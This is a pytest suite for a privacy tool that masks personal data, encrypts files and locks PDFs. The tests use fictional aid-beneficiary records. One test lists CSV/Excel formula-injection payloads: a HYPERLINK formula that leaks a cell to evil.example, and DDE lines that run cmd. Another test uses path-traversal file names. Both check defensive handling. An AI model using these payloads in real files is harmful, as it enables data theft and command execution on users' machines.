import os
from pathlib import Path

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

import pytest  # noqa: E402
from PySide6.QtWidgets import QApplication  # noqa: E402

from encryptra.core import documents, filecrypt, masking, pdflock  # noqa: E402
from encryptra.core.vault import KIND_FILE, Vault, VaultError, WrongPassword  # noqa: E402

app = QApplication.instance() or QApplication([])   # writing a PDF needs one

NOTE = ("Hadiza Ibrahim (0803 555 1234, hadiza@example.org) at Zamfara Shelter needs water. "
        "Hadiza said Mallam Musa Garba visited. NIN 12345678901, born 12/03/1990. "
        "Blessing and hope.")


def test_mask_and_restore_round_trip():
    det = masking.Detector({"Hadiza Ibrahim": "PERSON", "Zamfara Shelter": "PLACE", "Blessing Okafor": "PERSON"})
    session = masking.Session()
    masked = masking.mask_text(NOTE, det, session)
    secrets = ("Hadiza", "0803 555 1234", "hadiza@example.org", "Zamfara", "Musa Garba", "12345678901", "12/03/1990")
    for secret in secrets:
        assert secret not in masked, secret
    assert "[PERSON_1]" in masked and "[PLACE_1]" in masked
    assert "Blessing and hope" not in masked     # capitalised name is hidden...
    assert "hope." in masked                      # ...ordinary word is not
    restored, n = masking.restore(masked, session.mapping)
    assert restored == NOTE and n >= 8


def test_restore_accepts_ai_variations():
    mapping = {"PERSON_1": "Hadiza Ibrahim", "PLACE_2": "Kano"}
    text, n = masking.restore("Dear [Person 1] in PLACE_2, see [PERSON_9].", mapping)
    assert text == "Dear Hadiza Ibrahim in Kano, see [PERSON_9]." and n == 2


def test_names_at_sentence_start_are_suggested():
    found = {d.text: d.enabled for d in masking.Detector().find("Hadiza Ibrahim needs water. The Kano Office called.")}
    assert found == {"Hadiza Ibrahim": False, "Kano Office": False}   # listed, staff decide


def test_never_hide_list_wins():
    det = masking.Detector({"Encryptra": "OTHER"}, never=["Encryptra"])
    assert det.find("Encryptra helps") == []


def test_same_value_same_token():
    s = masking.Session()
    assert s.token_for("PERSON", "Amina  Yusuf") == s.token_for("PERSON", "amina yusuf") == "PERSON_1"
    assert s.token_for("PERSON", "John") == "PERSON_2"


def test_table_columns_are_guessed_and_masked(tmp_path: Path):
    csv_file = tmp_path / "cases.csv"
    csv_file.write_text("Case_id,Full_name,Age,Location,message\n"
                        "1001,Maryam Muhammad,34,Kano Shelter,Maryam needs school for two children\n",
                        encoding="utf-8-sig")
    table = documents.read_table(csv_file)
    roles = {c.name: (c.role, c.kind) for c in table.columns}
    assert roles["Full_name"] == (documents.HIDE, "PERSON")
    assert roles["Location"] == (documents.HIDE, "PLACE")
    assert roles["Age"][0] == documents.KEEP
    assert roles["message"][0] == documents.SCAN
    det = masking.Detector()
    documents.add_known_terms(table, det)
    safe = masking.mask_text(documents.table_to_text(table.headers, table.rows), det, masking.Session())
    assert "Maryam" not in safe and "Kano Shelter" not in safe and "[PERSON_1]" in safe


def test_file_encrypt_decrypt_and_tamper(tmp_path: Path):
    src = tmp_path / "report.pdf"
    src.write_bytes(b"%PDF" + bytes(range(256)) * 9000)   # > 2 chunks
    key, key_id = filecrypt.new_key(), "ab" * 16
    enc = filecrypt.encrypt_file(src, tmp_path, key_id, key)
    assert filecrypt.read_key_id(enc) == key_id
    out_dir = tmp_path / "out"
    out_dir.mkdir()
    assert filecrypt.decrypt_file(enc, out_dir, key).read_bytes() == src.read_bytes()

    with pytest.raises(filecrypt.DecryptError):
        filecrypt.decrypt_file(enc, out_dir, filecrypt.new_key())
    data = enc.read_bytes()
    enc.write_bytes(data[:-50])                                   # cut short
    with pytest.raises(filecrypt.DecryptError):
        filecrypt.decrypt_file(enc, out_dir, key)
    assert not list(out_dir.glob("*.part"))


def test_empty_file(tmp_path: Path):
    src = tmp_path / "empty.txt"
    src.write_bytes(b"")
    key = filecrypt.new_key()
    enc = filecrypt.encrypt_file(src, tmp_path, "cd" * 16, key)
    (tmp_path / "o").mkdir()
    assert filecrypt.decrypt_file(enc, tmp_path / "o", key).read_bytes() == b""


def test_key_text_round_trip():
    key = filecrypt.new_key()
    assert filecrypt.parse_key(filecrypt.export_key("ef" * 16, key)) == ("ef" * 16, key)
    with pytest.raises(ValueError):
        filecrypt.parse_key("ENCRYPTRA1:abc:def")


def test_pdf_lock_unlock(tmp_path: Path):
    from pypdf import PdfWriter
    src = tmp_path / "letter.pdf"
    w = PdfWriter()
    w.add_blank_page(200, 200)
    w.write(str(src))
    password = pdflock.new_password()
    locked = pdflock.lock_pdf(src, tmp_path, password)
    assert pdflock.is_locked(locked)
    with pytest.raises(pdflock.PdfError):
        pdflock.unlock_pdf(locked, tmp_path, ["wrong"])
    unlocked = pdflock.unlock_pdf(locked, tmp_path, ["wrong", password])
    assert not pdflock.is_locked(unlocked) and unlocked.name == "letter (unlocked).pdf"
    _assert_private(unlocked)


def test_vault(tmp_path: Path):
    path = tmp_path / "vault.json"
    v = Vault(path)
    with pytest.raises(VaultError):
        v.create("short")
    v.create("correct horse battery")
    entry = v.add(KIND_FILE, "report.pdf", secret="abc")
    v.lock()
    with pytest.raises(WrongPassword):
        v.unlock("wrong password!!")
    v.unlock("correct horse battery")
    assert v.get(entry.id).label == "report.pdf"
    v.change_password("correct horse battery", "a new long password")
    v.lock()
    v.unlock("a new long password")
    assert len(v.entries) == 1


def test_password_change_leaves_no_copy_openable_with_old_password(tmp_path: Path):
    v = Vault(tmp_path / "keys.vault")
    v.create("old password here")
    v.add(KIND_FILE, "a.pdf", secret="x")
    v.change_password("old password here", "new password here")
    previous = Vault(tmp_path / "keys.previous")
    with pytest.raises(WrongPassword):
        previous.unlock("old password here")
    previous.unlock("new password here")


def test_expired_keys_are_destroyed_everywhere(tmp_path: Path):
    from datetime import date, timedelta

    from encryptra.core.vault import KIND_MASK
    v = Vault(tmp_path / "keys.vault")
    v.create("long enough password")
    v.settings.mask_days = 30
    old = v.add(KIND_MASK, "case note", mapping={"PERSON_1": "Hadiza Ibrahim"})
    kept = v.add(KIND_FILE, "report.pdf", secret="x")          # file_days is 0: kept until deleted
    assert old.expires == (date.today() + timedelta(days=30)).isoformat() and kept.expires == ""
    assert v.purge_expired(date.today()) == []
    assert v.purge_expired(date.today() + timedelta(days=30)) == ["case note"]
    assert [e.id for e in v.entries] == [kept.id]
    for copy in (v.path, v.path.with_suffix(".previous")):     # the crash-guard copy forgets it too
        probe = Vault(copy)
        probe.unlock("long enough password")
        assert probe.get(old.id) is None


def test_tampered_password_settings_are_refused(tmp_path: Path):
    import json
    v = Vault(tmp_path / "keys.vault")
    v.create("long enough password")
    for n in (2, 2**30):    # too weak to protect the keys / more memory than any laptop has
        outer = json.loads(v.path.read_text())
        outer["kdf"]["n"] = n
        v.path.write_text(json.dumps(outer))
        with pytest.raises(VaultError):
            Vault(v.path).unlock("long enough password")


def test_vault_is_private_to_the_user(tmp_path: Path):
    import os
    import stat
    v = Vault(tmp_path / "keys.vault")
    v.create("long enough password")
    if os.name == "posix":
        assert stat.S_IMODE(os.stat(v.path).st_mode) == 0o600


def test_encrypted_name_cannot_escape_output_folder():
    for evil in ("../../etc/passwd", "..\\..\\Windows\\win.ini", "..", "", "/abs/x.txt"):
        name = filecrypt._safe_name(evil)
        assert "/" not in name and "\\" not in name and name not in ("", ".", "..")


def test_rows_that_still_stand_out_are_counted(tmp_path: Path):
    csv_file = tmp_path / "people.csv"
    rows = ["Name,Age,Sex,Children"] + [f"Person {i},30,F,2" for i in range(4)] + ["Amina Bello,71,F,7"]
    csv_file.write_text("\n".join(rows) + "\n", encoding="utf-8")
    table = documents.read_table(csv_file)
    assert table.columns[0].role == documents.HIDE
    rare, columns = documents.rare_rows(table)
    assert rare == 1 and set(columns) == {"Age", "Sex", "Children"}   # only the 71-year-old stands out
    table.columns[1].role = documents.HIDE                       # hiding Age is not enough...
    assert documents.rare_rows(table)[0] == 1                    # ...she is the only one with 7 children
    table.columns[3].role = documents.HIDE
    assert documents.rare_rows(table) == (0, ["Sex"])


def test_names_stop_at_the_end_of_the_line():
    found = [d.text for d in masking.Detector().find("Name: Mrs Hadiza Ibrahim\nPhone: 0803 555 1234\n"
                                                     "Called Amina Yusuf\nAddress: Block C")]
    assert found == ["Mrs Hadiza Ibrahim", "0803 555 1234", "Amina Yusuf"]


def test_word_files_without_a_header_are_read(tmp_path: Path):
    from docx import Document
    doc = Document()
    doc.add_paragraph("Hadiza Ibrahim needs water.")
    doc.save(str(tmp_path / "plain.docx"))
    doc.sections[0].header.paragraphs[0].text = "Hope Bridge Foundation"
    doc.save(str(tmp_path / "header.docx"))
    plain = Document(str(tmp_path / "plain.docx"))
    assert [p.text for p in documents._docx_paragraphs(plain)] == ["Hadiza Ibrahim needs water."]
    assert plain.sections[0].header.is_linked_to_previous      # reading did not add a header
    assert "Hope Bridge Foundation" in documents.read_docx_text(tmp_path / "header.docx")


def test_sentence_start_verbs_are_not_part_of_a_name():
    text = "Met Amina Yusuf at the clinic. Visited Musa Garba. Spoke To Hadiza Ibrahim. Grace Adeyemi came."
    found = [d.text for d in masking.Detector().find(text)]
    assert found == ["Amina Yusuf", "Musa Garba", "Hadiza Ibrahim", "Grace Adeyemi"]


def test_a_name_ticked_once_is_hidden_everywhere():
    text = ("The caseworker visited with Hajiya Fatima Bello. Name: Mrs Hadiza Ibrahim\n"
            "Need,Who\nDisability support,Fatima Bello\nHealth,Hadiza Ibrahim\n")
    found = masking.Detector().find(text)
    assert {d.text: d.enabled for d in found if "Bello" in d.text or "Hadiza" in d.text} == \
        {"Fatima Bello": True, "Mrs Hadiza Ibrahim": True, "Hadiza Ibrahim": True}
    safe = masking.apply(text, found, masking.Session())
    assert "Bello" not in safe and "Hadiza" not in safe


def test_word_text_keeps_document_order(tmp_path: Path):
    """A table stays where it stands, a merged cell is read once, and a table inside a table is not lost."""
    from docx import Document
    doc = Document()
    doc.add_paragraph("Before the table")
    table = doc.add_table(rows=2, cols=2)
    table.cell(0, 0).merge(table.cell(0, 1)).text = "Merged title"
    table.cell(1, 0).text = "Hadiza Ibrahim"
    table.cell(1, 1).add_table(rows=1, cols=1).cell(0, 0).text = "Inner detail"
    doc.add_paragraph("After the table")
    doc.save(str(tmp_path / "order.docx"))
    lines = [line for line in documents.read_docx_text(tmp_path / "order.docx").split("\n") if line]
    assert lines == ["Before the table", "Merged title", "Hadiza Ibrahim", "Inner detail", "After the table"]


def _two_sheet_book(path: Path) -> None:
    from openpyxl import Workbook
    wb = Workbook()
    wb.active.title = "Empty"
    wb.create_sheet("Register").append(["Full Name"])
    wb["Register"].append(["Hadiza Ibrahim"])
    wb.create_sheet("Hidden staff").append(["Staff"])
    wb["Hidden staff"].append(["Musa Bello"])
    wb["Hidden staff"].sheet_state = "hidden"
    wb.save(path)


def test_every_filled_excel_sheet_can_be_read(tmp_path: Path):
    book = tmp_path / "book.xlsx"
    _two_sheet_book(book)
    assert documents.sheet_names(book) == ["Register", "Hidden staff"]
    assert documents.read_table(book).rows == [["Hadiza Ibrahim"]]    # an empty first sheet is skipped
    assert documents.read_table(book, "Hidden staff").rows == [["Musa Bello"]]


def _pdf(path: Path, text: str | None, password: str | None = None) -> None:
    """A one-page PDF holding text (or nothing, like a scan)."""
    from pypdf import PdfWriter
    from pypdf.generic import DecodedStreamObject, DictionaryObject, NameObject
    writer = PdfWriter()
    page = writer.add_blank_page(300, 200)
    if text:
        font = DictionaryObject({NameObject("/Type"): NameObject("/Font"), NameObject("/Subtype"): NameObject("/Type1"),
                                 NameObject("/BaseFont"): NameObject("/Helvetica")})
        page[NameObject("/Resources")] = DictionaryObject({NameObject("/Font"): DictionaryObject(
            {NameObject("/F1"): writer._add_object(font)})})
        stream = DecodedStreamObject()
        stream.set_data(f"BT /F1 12 Tf 20 100 Td ({text}) Tj ET".encode())
        page[NameObject("/Contents")] = writer._add_object(stream)
    if password is not None:
        writer.encrypt(password)
    with open(path, "wb") as f:
        writer.write(f)


def test_pdf_text_is_read_and_scans_and_passwords_are_refused(tmp_path: Path):
    _pdf(tmp_path / "letter.pdf", "Dear Hadiza Ibrahim")
    assert "Dear Hadiza Ibrahim" in documents.load_any_text(tmp_path / "letter.pdf")
    documents.save_text_pdf(tmp_path / "wrapped.pdf",
                            "Dear Partner,\nThank you for the\nsupport this year.\nOfficer\nemeka@hb.org")
    assert documents.read_pdf_text(tmp_path / "wrapped.pdf") == \
        "Dear Partner,\nThank you for the support this year.\nOfficer\nemeka@hb.org"
    _pdf(tmp_path / "open.pdf", "Dear Hadiza Ibrahim", password="")       # locked against editing only
    assert "Hadiza Ibrahim" in documents.load_any_text(tmp_path / "open.pdf")
    _pdf(tmp_path / "scan.pdf", None)
    with pytest.raises(documents.FileReadError, match="scan"):
        documents.load_any_text(tmp_path / "scan.pdf")
    _pdf(tmp_path / "locked.pdf", "Dear Hadiza Ibrahim", password="secret")
    with pytest.raises(documents.FileReadError, match="password"):
        documents.load_any_text(tmp_path / "locked.pdf")


@pytest.mark.parametrize("text, name", [
    ("Herr Müller kam gestern.", "Müller"),
    ("Mme Dupont a appelé.", "Dupont"),
    ("La Señora María José García llamó.", "María José García"),
    ("Dr. Jan van der Berg signed it.", "Jan van der Berg"),
    ("Je m'appelle Élodie Martin.", "Élodie Martin"),
    ("Mr O'Brien and Mr McDonald came.", "O'Brien"),
])
def test_european_names_after_a_title_are_ticked(text, name):
    found = {d.text: (d.kind, d.enabled) for d in masking.Detector().find(text)}
    assert found.get(name) == ("PERSON", True), found


def test_european_names_are_suggested():
    found = {d.text: (d.enabled, d.label) for d in masking.Detector().find(
        "We met Seán Ó Briain and Zofia Łukasiewicz. Łukasz said he would come back.")}
    assert found["Seán Ó Briain"] == (False, "Possible name")
    assert found["Zofia Łukasiewicz"] == (False, "Possible name")
    assert found["Łukasz"] == (False, "Common first name")   # a first name on its own


def test_titles_that_are_also_words_do_not_tick_names():
    found = {d.text: d.enabled for d in masking.Detector().find("The Pan African Congress met Lady Health Workers.")}
    assert not any(found.values()), found


def _assert_private(path: Path) -> None:
    import os
    import stat
    if os.name == "posix":
        assert stat.S_IMODE(os.stat(path).st_mode) == 0o600, path


def test_opened_files_are_private_to_the_user(tmp_path: Path):
    src = tmp_path / "case.txt"
    src.write_text("Hadiza Ibrahim")
    key = filecrypt.new_key()
    enc = filecrypt.encrypt_file(src, tmp_path, "ab" * 16, key)
    (tmp_path / "out").mkdir()
    _assert_private(filecrypt.decrypt_file(enc, tmp_path / "out", key))


ATTACKS = ['=HYPERLINK("https://evil.example/?d="&A2,"More info")', "@SUM(1+1)*cmd|' /C calc'!A0",
           "+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "\t=1+1"]
SAFE = ["+234 803 555 1234", "-5", "-1.50", "0803 555 1234", "Hadiza Ibrahim", "", "a=b"]


def test_saved_spreadsheets_never_run_formulas_from_the_reply(tmp_path: Path):
    import csv

    from openpyxl import load_workbook
    rows = [[v, "x"] for v in ATTACKS + SAFE]
    documents.save_table(tmp_path / "r.xlsx", ["note", "other"], rows)
    sheet = load_workbook(tmp_path / "r.xlsx").active
    cells = [c for row in sheet.iter_rows(min_row=2) for c in row[:1]]
    assert all(c.data_type != "f" for c in cells)   # stored as text, so Excel shows it and never runs it
    assert [c.value or "" for c in cells] == ATTACKS + SAFE   # and the words are unchanged

    documents.save_table(tmp_path / "r.csv", ["note", "other"], rows)
    with open(tmp_path / "r.csv", encoding="utf-8-sig", newline="") as f:
        saved = [r[0] for r in csv.reader(f)][1:]
    assert all(v.startswith("'") for v in saved[:len(ATTACKS)])
    assert saved[len(ATTACKS):] == SAFE   # phone numbers and signed numbers are left alone


def test_french_column_headings_are_recognised():
    kinds = {
        "PERSON": ["Nom complet", "NOM", "Prénom", "Prénoms", "Bénéficiaire", "Nom de la mère", "Époux", "Tutrice"],
        "PHONE": ["Téléphone", "N° de portable"],
        "EMAIL": ["Courriel", "Adresse e-mail"],
        "PLACE": ["Adresse", "Quartier", "Ville", "Commune", "Refuge", "Lieu de naissance", "Domicile"],
        "ID": ["Numéro d'identité", "NPI", "CNI", "Passeport", "Carte d'électeur"],
        "ACCOUNT": ["Compte bancaire", "RIB"],
        "CARD": ["Carte bancaire"],
        "DATE": ["Date de naissance", "Né(e) le"],
        "SENSITIVE": ["État de santé", "Maladie", "Handicap", "VIH", "Ethnie", "Traitement", "Demandeur d'asile"],
        "VEHICLE": ["Immatriculation"],
    }
    for kind, headers in kinds.items():
        for header in headers:
            col = documents.suggest_column(header, ["valeur"])
            assert (col.role, col.kind) == (documents.HIDE, kind), header
    for header in ("Observations", "Remarques", "Compte rendu", "Récit"):
        assert documents.suggest_column(header, ["un texte"]).role == documents.SCAN, header
    for header in ("Sexe", "Âge", "Nombre d'enfants", "Montant", "Statut", "Total"):
        assert documents.suggest_column(header, ["3"]).role == documents.KEEP, header


@pytest.mark.parametrize("header, kind", [
    ("Nom_complet", "PERSON"), ("NomComplet", "PERSON"), ("Personne à contacter", "PERSON"),
    ("Contact d'urgence", "PERSON"), ("Chef de ménage", "PERSON"), ("Survivante", "PERSON"), ("Victime", "PERSON"),
    ("Patient(e)", "PERSON"), ("Surnom", "PERSON"), ("etat_sante", "SENSITIVE"), ("Confession religieuse", "SENSITIVE"),
    ("Pathologie", "SENSITIVE"), ("Malade", "SENSITIVE"), ("Viol", "SENSITIVE"), ("Groupe sanguin", "SENSITIVE"),
    ("Vulnérabilité", "SENSITIVE"), ("Statut de réfugié", "SENSITIVE"), ("Déficience", "SENSITIVE"),
    ("N° de pièce", "ID"), ("Permis de conduire", "ID"), ("NIF", "ID"), ("NINA", "ID"), ("Mail", "EMAIL"),
    ("Courrier électronique", "EMAIL"), ("Téléphone du chef de ménage", "PHONE"), ("Portable du tuteur", "PHONE"),
    # English headings that look like French ones keep their own meaning
    ("Medical card", "ID"), ("Mail address", "PLACE"),
])
def test_more_headings_are_hidden(header, kind):
    col = documents.suggest_column(header, ["valeur"])
    assert (col.role, col.kind) == (documents.HIDE, kind)


@pytest.mark.parametrize("header", ["Refugee", "Residence status", "Portable generator", "Traitement des données",
                                    "Nombre de bénéficiaires", "Nombre de victimes"])
def test_headings_that_only_look_personal_are_kept(header):
    assert documents.suggest_column(header, ["3"]).role == documents.KEEP


def test_unlocking_a_mac_style_accented_name_drops_the_suffix(tmp_path):
    import unicodedata

    from pypdf import PdfWriter

    src = tmp_path / unicodedata.normalize("NFD", "autre (verrouillé).pdf")
    writer = PdfWriter()
    writer.add_blank_page(100, 100)
    writer.encrypt("mot de passe")
    writer.write(src)
    assert pdflock.unlock_pdf(src, tmp_path, ["mot de passe"]).name == "autre (unlocked).pdf"
